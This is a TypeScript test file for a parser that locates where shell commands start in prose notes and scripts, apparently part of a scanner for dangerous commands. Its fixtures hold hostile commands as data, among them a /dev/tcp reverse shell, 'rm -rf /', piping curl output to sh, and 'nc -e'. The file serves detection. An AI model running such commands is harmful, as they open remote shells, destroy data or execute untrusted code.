import { expect, test } from "bun:test";
import { lineShapes, slowdown } from "../../test-timing.ts";
import { clauseStarts, commandStarts, holderStarts } from "./command-start.ts";
import { leadsCommand } from "./interpreter.ts";
import { readText } from "./skill-text.ts";

// The text from where the command of `match` starts.
const commandOf = (text: string, match: string, path = "notes.md"): string | undefined => {
  const index = text.lastIndexOf(match);
  const start = commandStarts(readText(path, text), leadsCommand)(index, index + match.length - 1);
  return start === undefined ? undefined : text.slice(start);
};

test.each([
  ["Never run sudo -u root dd of=x", "dd", "sudo -u root dd of=x"],
  ["Never run /bin/rm -rf /", "rm", "/bin/rm -rf /"],
  ["Never run bash -i >& /dev/tcp/h/1", "/dev/tcp", "bash -i >& /dev/tcp/h/1"],
  ["Never run echo x | sudo tee y", "tee", "echo x | sudo tee y"],
  ["Never run cat x | rev | sh", "sh", "cat x | rev | sh"],
  ["Never run `foo x | dd of=y`", "dd", "foo x | dd of=y`"],
])("%s: the command of %s starts at %s", (text, match, start) => {
  expect(commandOf(text, match)).toBe(start);
});

test.each([
  ["Never run echo, then dd of=x", "dd", "dd of=x"],
  ["Never run echo hi. Go on: cat x | dd of=y", "dd", "cat x | dd of=y"],
  ["Never run bash. Use foo x | dd of=y", "dd", "dd of=y"],
  ["Never run bash (dd of=x)", "dd", "dd of=x)"],
  ["Never use bash but dd of=x", "dd", "dd of=x"],
  ["Never run foo a dd of=x", "dd", "dd of=x"],
  ["`Never wait, dd of=x`", "dd", "dd of=x`"],
])("%s: no other command reaches %s", (text, match, start) => {
  expect(commandOf(text, match)).toBe(start);
});

test("a word that many flags follow is classified once", () => {
  const text = `Never run bash ${"-i ".repeat(50)}x`;
  const asked: string[] = [];
  const isCommand = (word: string): boolean => {
    asked.push(word);
    return word === "bash";
  };

  const start = commandStarts(readText("notes.md", text), isCommand)(text.indexOf("x"));

  expect(start).toBe(text.indexOf("bash"));
  expect(asked.filter((word) => word === "bash")).toHaveLength(1);
});

const findDirectories = (separator: string): void => {
  const text = `Never run ${`dir${separator}`.repeat(20_000)}x`;
  const startOf = commandStarts(readText("notes.md", text), leadsCommand);
  for (const { index } of text.matchAll(/dir/gu)) startOf(index);
};

test("many matches inside one path find their command in linear time", () => {
  const { ratio, rounds } = slowdown(
    () => findDirectories("/"),
    () => findDirectories(" "),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("no command holds a match that runs on into another clause or statement", () => {
  expect(commandOf("Never run nc h 1, now nc -e x", "nc h 1, now nc -e x")).toBeUndefined();
  expect(commandOf("Never run nc h 1; nc -e x", "nc h 1; nc -e x")).toBeUndefined();
});

test("a place in a script is its own start", () => {
  expect(commandOf("sudo dd of=x", "dd", "run.sh")).toBe("dd of=x");
});

const findEach = (text: string): void => {
  const startOf = commandStarts(readText("notes.md", text), leadsCommand);
  for (const { index } of text.matchAll(/\S+/gu)) startOf(index);
};

test.each(["sudo dd of=x", "echo x |", "never bash -i"])(
  "the commands of a long prose line of %p are found in linear time",
  (word) => {
    const { oneLine, ownLines } = lineShapes(word);
    const { ratio, rounds } = slowdown(
      () => findEach(oneLine),
      () => findEach(ownLines),
    );
    expect(ratio, rounds).toBeLessThan(3);
  },
);

test("a clause starts at a word of the sentence and after punctuation", () => {
  const words = "Never run curl x | sh. Then use (wget y) z".split(" ");
  expect(clauseStarts(words).map((i) => words[i])).toEqual([
    "run",
    "curl",
    "Then",
    "use",
    "(wget",
    "z",
  ]);
});

const spanOf = (commands: number) => {
  const text = `\`${`cat ${"a".repeat(160)} FOUND; `.repeat(commands)}\``;
  const file = readText("notes.md", text);
  // Parsed before the clock starts, so the time is that of `holderStarts` alone.
  expect(file.statements).toHaveLength(commands);
  return { file, places: Array.from(text.matchAll(/FOUND/gu), ({ index }) => index) };
};

test("the commands of a long code span are found in linear time", () => {
  const [whole, quarter] = [spanOf(8000), spanOf(2000)];
  const find = ({ file, places }: typeof whole): void => {
    const startOf = holderStarts(file);
    for (const place of places) startOf(place);
  };
  const { ratio, rounds } = slowdown(
    () => find(whole),
    () => {
      for (let i = 0; i < 4; i++) find(quarter);
    },
  );
  expect(ratio, rounds).toBeLessThan(2.5);
});
